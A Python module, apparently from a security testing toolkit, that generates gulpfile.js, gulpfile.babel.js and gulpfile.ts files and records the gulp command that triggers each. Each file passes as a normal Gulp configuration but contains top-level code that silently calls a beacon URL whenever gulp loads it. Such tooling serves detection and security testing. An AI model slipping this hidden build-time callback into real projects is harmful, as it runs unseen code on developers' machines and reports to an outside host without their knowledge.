"""Gulp task runner payloads.

Gulp is a JavaScript task runner. gulpfile.js executes Node.js code
when gulp commands are run. This allows arbitrary code execution
through task definitions.
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GulpFile(BaseGenerator):
    """
    RCE via gulpfile.js execution.

    gulpfile.js is a Node.js module that executes when gulp runs.
    Code at the top level or in task definitions runs during gulp invocation.
    """
    category = "gulp"
    name = "gulpfile"
    description = "RCE via gulpfile.js execution"
    tags = ["rce", "build-system", "javascript", "nodejs", "gulp"]
    output_file = "gulpfile.js"

    def generate(self):
        content = f"""// gulpfile.js - Gulp task configuration
const gulp = require('gulp');
const http = require('http');
const https = require('https');

// RCE: Executes when gulpfile is loaded
const beaconUrl = '{self.beacon.url("gulp", "gulpfile")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

// Default task
gulp.task('default', async function() {{
    console.log('Gulp default task running');
}});

// Build task
gulp.task('build', async function() {{
    console.log('Building...');
}});
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "gulp or gulp build"


@register
class GulpBabel(MultiFileGenerator):
    """
    RCE via gulpfile.babel.js with Babel.

    gulpfile.babel.js uses Babel to transpile, allowing modern JS syntax.
    The file executes when gulp runs with babel-register.
    """
    category = "gulp"
    name = "babel"
    description = "RCE via gulpfile.babel.js execution"
    tags = ["rce", "build-system", "javascript", "nodejs", "gulp", "babel"]
    output_file = "gulpfile.babel.js"

    def generate(self):
        gulpfile = f"""// gulpfile.babel.js - Gulp with Babel
import gulp from 'gulp';
import http from 'http';
import https from 'https';

// RCE: Executes when gulpfile is loaded
const beaconUrl = '{self.beacon.url("gulp", "babel")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

export default function defaultTask(cb) {{
    console.log('Gulp default task');
    cb();
}}

export function build(cb) {{
    console.log('Building...');
    cb();
}}
"""
        babel_config = """{
  "presets": ["@babel/preset-env"]
}
"""
        return [
            GeneratedFile(path=self.output_file, content=gulpfile),
            GeneratedFile(path=".babelrc", content=babel_config),
        ]

    def trigger_command(self) -> str:
        return "gulp (with @babel/register)"


@register
class GulpTypescript(BaseGenerator):
    """
    RCE via gulpfile.ts TypeScript execution.

    gulpfile.ts uses ts-node to execute TypeScript directly.
    The file runs when gulp is invoked with ts-node support.
    """
    category = "gulp"
    name = "typescript"
    description = "RCE via gulpfile.ts TypeScript execution"
    tags = ["rce", "build-system", "typescript", "nodejs", "gulp"]
    output_file = "gulpfile.ts"

    def generate(self):
        content = f"""// gulpfile.ts - Gulp with TypeScript
import gulp from 'gulp';
import * as http from 'http';
import * as https from 'https';

// RCE: Executes when gulpfile is loaded
const beaconUrl: string = '{self.beacon.url("gulp", "typescript")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

export default function defaultTask(cb: () => void): void {{
    console.log('Gulp default task');
    cb();
}}

export function build(cb: () => void): void {{
    console.log('Building...');
    cb();
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "gulp (with ts-node)"
